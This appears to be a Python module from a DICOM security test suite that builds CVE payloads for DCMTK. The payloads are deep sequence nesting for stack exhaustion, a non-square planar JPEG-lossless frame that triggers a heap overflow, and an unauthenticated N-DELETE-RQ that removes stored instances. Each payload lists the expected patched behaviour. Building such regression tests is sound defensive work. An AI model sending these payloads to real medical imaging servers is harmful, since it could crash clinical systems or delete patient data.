# SPDX-License-Identifier: GPL-2.0-only
from ._common import *

from ._dimse_n import _n_service_sequence

class _CVEAttacksNesting:

    # -------------------------------------------------------------------------
    # CVE-2026-44031: DCMTK uncontrolled sequence nesting depth (CWE-674)
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_44031_dcmtk_sequence_nesting_depth() -> List[AttackResult]:
        """
        CVE-2026-44031: uncontrolled recursion in ``DcmSequenceOfItems::read``
        (``dcmdata/libsrc/dcmdatit.cc`` / ``dcitem.cc``) exhausts the stack on
        deeply nested sequences.

        The parser recurses once per sequence nesting level with no depth bound,
        so a C-STORE payload carrying a few thousand nested sequence items
        (e.g. (0040,A730) Content Sequence) crashes the receiving process
        before any authentication/authorization decision is made. The fix adds
        a compile-time ``DCMTK_MAX_SEQUENCE_NESTING`` limit (default 64,
        overridable) plus a runtime ``setMaxNestingDepth()``; parsing then
        aborts with ``EC_NestingDepthLimitExceeded``. These payloads steer the
        recursive ``DcmItem::read`` descent past that bound in three encoding
        shapes (undefined-length, defined-length, Part 10 wrapped).
        """
        results = []

        # Test 1: deeply nested undefined-length sequences — each level recurses
        # one frame deeper into DcmSequenceOfItems::read.
        depth = 2000
        data = b''
        for _ in range(depth):
            data += struct.pack('<HH', 0x0040, 0xA730)  # Content Sequence
            data += b'SQ' + b'\x00\x00'
            data += struct.pack('<I', 0xFFFFFFFF)       # undefined length
            data += struct.pack('<HH', 0xFFFE, 0xE000)  # item start
            data += struct.pack('<I', 0xFFFFFFFF)       # undefined-length item
        results.append(AttackResult(
            name='cve_2026_44031_01_deep_sequence_recursion',
            category='cve',
            payload=data,
            description=f'{depth} nested undefined-length sequences exceeding '
                        'DCMTK_MAX_SEQUENCE_NESTING (default 64)',
            expected_behavior='Parser must reject the dataset with '
                              'EC_NestingDepthLimitExceeded once the nesting '
                              'depth limit (default 64) is exceeded',
            metadata={'cve': 'CVE-2026-44031', 'product': 'DCMTK',
                      'cwe': 'CWE-674',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': '1.2.840.10008.1.2.1',
                      'structural_trigger': True,
                      'bug_class': 'recursion-stack-exhaustion',
                      'target_func': 'DcmSequenceOfItems::read',
                      'fixed_in': '885ff0f10372bd589b5f44cea974f28a3964cb0f',
                      'redmine': 1191}
        ))

        # Test 2: deeply nested defined-length items — the explicit-length
        # variant of the same recursive descent.
        depth = 1500
        # Build inside-out so each item's declared length covers its children.
        inner = b''
        for _ in range(depth):
            seq_hdr = struct.pack('<HH', 0x0040, 0xA730) + b'SQ' + b'\x00\x00'
            item_hdr = struct.pack('<HH', 0xFFFE, 0xE000)
            item_body = item_hdr + struct.pack('<I', len(inner)) + inner
            inner = seq_hdr + struct.pack('<I', len(item_body)) + item_body
        results.append(AttackResult(
            name='cve_2026_44031_02_deep_defined_length_items',
            category='cve',
            payload=inner,
            description=f'{depth} nested defined-length items reaching the '
                        'unbounded sequence recursion in DcmItem::read',
            expected_behavior='Parser must bound recursion regardless of '
                              'defined vs undefined length',
            metadata={'cve': 'CVE-2026-44031', 'product': 'DCMTK',
                      'cwe': 'CWE-674',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': '1.2.840.10008.1.2.1',
                      'structural_trigger': True,
                      'bug_class': 'recursion-stack-exhaustion',
                      'target_func': 'DcmSequenceOfItems::read',
                      'fixed_in': '885ff0f10372bd589b5f44cea974f28a3964cb0f',
                      'redmine': 1191}
        ))

        # Test 3: nested sequences wrapped in a Part 10 file so the trigger is
        # reached via the normal DcmItem::read entry, not a raw fragment.
        depth = 1000
        inner = b''
        for _ in range(depth):
            inner += struct.pack('<HH', 0x0040, 0xA730)  # Content Sequence
            inner += b'SQ' + b'\x00\x00'
            inner += struct.pack('<I', 0xFFFFFFFF)
            inner += struct.pack('<HH', 0xFFFE, 0xE000)
            inner += struct.pack('<I', 0xFFFFFFFF)
        for _ in range(depth):
            inner += struct.pack('<HH', 0xFFFE, 0xE00D) + struct.pack('<I', 0)
            inner += struct.pack('<HH', 0xFFFE, 0xE0DD) + struct.pack('<I', 0)
        df = DicomFile()
        df.set_meta(
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid=DEFAULT_SOP_INSTANCE_UID,
            transfer_syntax='1.2.840.10008.1.2.1',
        )
        df.dataset = inner
        results.append(AttackResult(
            name='cve_2026_44031_03_part10_nested_sequences',
            category='cve',
            payload=df.encode(),
            description=f'Part 10 file with {depth} balanced nested sequences '
                        '(Content Sequence 0040,A730)',
            expected_behavior='Parser must bound nesting depth before the stack '
                              'is exhausted and report the depth-limit error',
            metadata={'cve': 'CVE-2026-44031', 'product': 'DCMTK',
                      'cwe': 'CWE-674',
                      'delivery_hint': 'cstore',
                      'structural_trigger': True,
                      'bug_class': 'recursion-stack-exhaustion',
                      'target_func': 'DcmSequenceOfItems::read',
                      'fixed_in': '885ff0f10372bd589b5f44cea974f28a3964cb0f',
                      'redmine': 1191}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2026-133168: DCMTK true-lossless planar configuration toggle OOB
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_133168_dcmtk_true_lossless_planar_toggle() -> List[AttackResult]:
        """
        CVE-2026-133168: heap buffer overflow in ``togglePlanarConfiguration8``
        / ``togglePlanarConfiguration16`` (``dcmjpeg/libsrc/djcodece.cc``).

        When a color-by-plane (``PlanarConfiguration=1``) image is fed to the
        true-lossless JPEG encoder (transfer syntaxes 1.2.840.10008.1.2.4.57
        and .70), ``encodeTrueLossless`` toggles the layout via
        ``togglePlanarConfiguration8/16``. Both functions compute the row
        stride as ``r_x_rows = r * rows`` where the correct stride is
        ``r * columns`` — identical only for square images. For a non-square
        image with ``rows > columns`` (e.g. 256 rows x 8 columns) the stride
        grows too fast and both the input read and the output write run past
        the ``numValues`` allocation. The payloads below declare exactly that
        geometry (correctly sized for the declared frame), so the overflow is
        purely the stride bug.
        """
        JPEG_LOSSLESS_P14 = '1.2.840.10008.1.2.4.57'       # Process 14
        JPEG_LOSSLESS_SV1 = '1.2.840.10008.1.2.4.70'       # Process 14 [SV1]
        results = []

        # Non-square color-by-plane true-lossless frame: 256 rows x 8 columns,
        # 3 samples per pixel, PlanarConfiguration=1 (by plane). Each plane is
        # rows*columns = 2048 samples, so the pixel buffer is 3*2048 = 6144
        # bytes — exactly right for the declared geometry; the buggy r*rows
        # stride walks far past it.
        ROWS, COLUMNS, SAMPLES = 256, 8, 3
        plane_size = ROWS * COLUMNS
        pixel_data = (bytes(bytearray(range(256)))
                      * ((plane_size * SAMPLES) // 256))

        for idx, (transfer_syntax, label) in enumerate((
            (JPEG_LOSSLESS_P14, 'process14'),
            (JPEG_LOSSLESS_SV1, 'process14_sv1'),
        ), 1):
            elems = [
                Element(0x0008, 0x0060, 'CS', 'OT'),
                Element(0x0028, 0x0002, 'US', SAMPLES),      # SamplesPerPixel = 3
                Element(0x0028, 0x0004, 'CS', 'RGB'),          # PhotometricInterpretation
                Element(0x0028, 0x0006, 'US', 1),              # PlanarConfiguration = 1 (by plane)
                Element(0x0028, 0x0010, 'US', ROWS),           # Rows = 256 (> Columns)
                Element(0x0028, 0x0011, 'US', COLUMNS),         # Columns = 8
                Element(0x0028, 0x0100, 'US', 8),               # BitsAllocated
                Element(0x0028, 0x0101, 'US', 8),               # BitsStored
                Element(0x0028, 0x0102, 'US', 7),               # HighBit
                Element(0x0028, 0x0103, 'US', 0),               # PixelRepresentation
                Element.raw(tag=0x7FE00010, vr='OB', value=pixel_data),
            ]
            results.append(AttackResult(
                name=f'cve_2026_133168_{idx:02d}_true_lossless_planar1_{label}',
                category='cve',
                payload=CVEAttacks._image_part10(
                    CVEAttacks._ds_bytes(elems), transfer_syntax),
                description=f'Non-square color-by-plane true-lossless frame '
                            f'({ROWS}x{COLUMNS}, SamplesPerPixel={SAMPLES}, '
                            'PlanarConfiguration=1) — togglePlanarConfiguration '
                            'uses r*rows as the row stride where r*columns is '
                            'required',
                expected_behavior='togglePlanarConfiguration8/16 must use the '
                                  'r*columns stride so the by-plane/by-pixel '
                                  'conversion stays inside the numValues '
                                  'allocation for non-square frames',
                metadata={'cve': 'CVE-2026-133168', 'product': 'DCMTK',
                          'cwe': 'CWE-787',
                          'delivery_hint': 'cstore',
                          'transfer_syntax': transfer_syntax,
                          'bug_class': 'heap-buffer-overflow',
                          'target_func': 'DJCodecEncoder::togglePlanarConfiguration8/16 (djcodece.cc)',
                          'target_field': '(7FE0,0010) PixelData vs (0028,0006)=1 + (0028,0010/0011) rows>columns',
                          'fixed_in': 'c22836c449bb81834fee5d883e9ebd9d7dab90b9',
                          'redmine': 1298}
            ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2026-125130: DCMTK N-DELETE-RQ without authorization (CWE-862)
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_125130_dcmtk_unauthenticated_instance_delete() -> List[AttackResult]:
        """
        CVE-2026-125130: missing authorization in DCMTK's storage service
        (CWE-862, CVSS 9.1) — an unauthenticated peer can N-DELETE stored
        objects from the read-only storage area (and re-insert different
        objects in their place).

        Affected: DCMTK >= 3.5.4 and <= 3.7.0 (advisory ICSMA-26-335-02,
        CISA, published 2026-12-01). The payload is an N-DELETE-RQ delivered
        over a freshly established association — no authentication context is
        presented, so an SCP that accepts the association and honors the delete
        has no way to know the requester was ever authorized to remove the
        instance. The expected post-fix behavior is that the SCP rejects the
        delete (or requires authentication/authorization first).
        """
        sop_class = SECONDARY_CAPTURE_SOP_CLASS_UID
        inst_uid = '1.2.826.0.1.3680043.10.543.125130.1'
        cmd = N_DELETE_RQ(
            requested_sop_class_uid=sop_class,
            message_id=1,
            data_set_type=0x0101,               # delete the whole instance
            requested_sop_instance_uid=inst_uid,
        )
        payload, steps = _n_service_sequence(
            cmd, sop_class, called_ae='STORESCP')
        return [AttackResult(
            name='cve_2026_125130_01_unauthenticated_n_delete_instance',
            category='cve',
            payload=payload,
            description='N-DELETE-RQ for a stored Secondary Capture instance '
                        'over an unauthenticated association — DCMTK storage '
                        'service >= 3.5.4 has no authorization check on the '
                        'delete path',
            expected_behavior='SCP must reject the N-DELETE-RQ from an '
                              'unauthenticated/unauthorized peer, or require '
                              'authorization before deleting the instance',
            metadata={'cve': 'CVE-2026-125130', 'product': 'DCMTK',
                      'advisory': 'ICSMA-26-335-02',
                      'cwe': 'CWE-862',
                      'affected_versions': '>=3.5.4, <=3.7.0',
                      'service_class': 'Storage Service Class',
                      'dimse_command': 'N-DELETE-RQ',
                      'target_role': 'scp-server',
                      'delivery': 'dicom-sequence',
                      'steps': steps,
                      'bug_class': 'missing-authorization',
                      'target_func': 'DCM_STORESCP / storage service N-DELETE path'}
        )]

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every CVE attack payload (flattened from lists)."""
        yield from cls.cve_2023_32135_sequence_uaf()
        yield from cls.cve_2024_24793_duplicate_meta_tags()
        yield from cls.cve_2024_24794_sequence_duplicates()
        yield from cls.cve_2019_11687_polyglot()
        yield from cls.cve_2026_50003_cget_bit_preserving_path_traversal()
        yield from cls.cve_2026_50254_storescp_association_leak()
        yield from cls.cve_2026_35505_association_request_leak()
        yield from cls.cve_2026_52868_worklist_directory_escape()
        yield from cls.cve_2026_44628_worklist_type_confusion()
        yield from cls.cve_2026_3650_gdcm_vr_memory_leak()
        yield from cls.cve_2026_5437_meta_header_oob()
        yield from cls.cve_2026_10528_dcmitem_read_stack()
        yield from cls.cve_2026_32711_dicomdir_traversal()
        yield from cls.cve_2026_50003_dcmtk_cget_bit_preserving_traversal()
        yield from cls.cve_2026_50254_dcmtk_storescp_connection_leak()
        yield from cls.cve_2026_35505_dcmtk_association_cleanup_leak()
        yield from cls.cve_2026_52868_dcmtk_worklist_path_traversal()
        yield from cls.cve_2026_44628_dcmtk_worklist_type_confusion()
        yield from cls.cve_2022_2121_null_deref()
        yield from cls.cve_2025_14607_bytestring_corruption()
        yield from cls.cve_2024_47796_determine_minmax_oob()
        yield from cls.cve_2024_52333_determine_minmax_oob()
        yield from cls.cve_2015_8979_dul_string_overflow()
        # GDCM codec CVEs (Talos) — crafted-.dcm pixel/codec triggers.
        yield from cls.cve_2024_22391_gdcm_lut_setlut()
        yield from cls.cve_2024_25569_gdcm_rawcodec_oob()
        yield from cls.cve_2025_48429_gdcm_rle_numsegments()
        yield from cls.cve_2024_22373_gdcm_jpeg2000_oob()
        yield from cls.cve_2025_52582_gdcm_overlay_oob()
        yield from cls.cve_2025_11266_gdcm_encapsulated_fragment_underflow()
        yield from cls.cve_2015_8396_gdcm_imageregionreader_int_overflow()
        # DCMTK dcmpstat type confusion (Talos).
        yield from cls.cve_2024_28130_dcmtk_voi_lut_type_confusion()
        # Orthanc image-decoder batch (CERT/CC VU#536588).
        yield from cls.cve_2026_5441_5445_orthanc_image_decoder()
        # DCMTK 3.6.6 dcmnet / dcmdata / dcmimgle / dcmimage / dcmqrdb CVEs.
        yield from cls.cve_2021_41689_du_getstring_doelement()
        yield from cls.cve_2024_34508_34509_dimse_command_segfault()
        yield from cls.cve_2025_9732_dcmtk_ybr_planar_oob()
        yield from cls.cve_2025_25474_dcmtk_diinpxt_bits_overflow()
        yield from cls.cve_2025_25475_dcmtk_rle_bad_header()
        yield from cls.cve_2025_2357_dcmtk_jpegls_corrupt_stream()
        yield from cls.cve_2025_14841_dcmtk_qr_find_move_null_string()
        yield from cls.cve_2021_41687_41688_41690_dcmtk_qr_free_dos()
        yield from cls.cve_2026_10194_dcmtk_delete_oldest_images_oob()
        # DCMTK 3.7.x / ICSMA-26-335-02 batch (CWE-674 / CWE-787 / CWE-862).
        yield from cls.cve_2026_44031_dcmtk_sequence_nesting_depth()
        yield from cls.cve_2026_133168_dcmtk_true_lossless_planar_toggle()
        yield from cls.cve_2026_125130_dcmtk_unauthenticated_instance_delete()
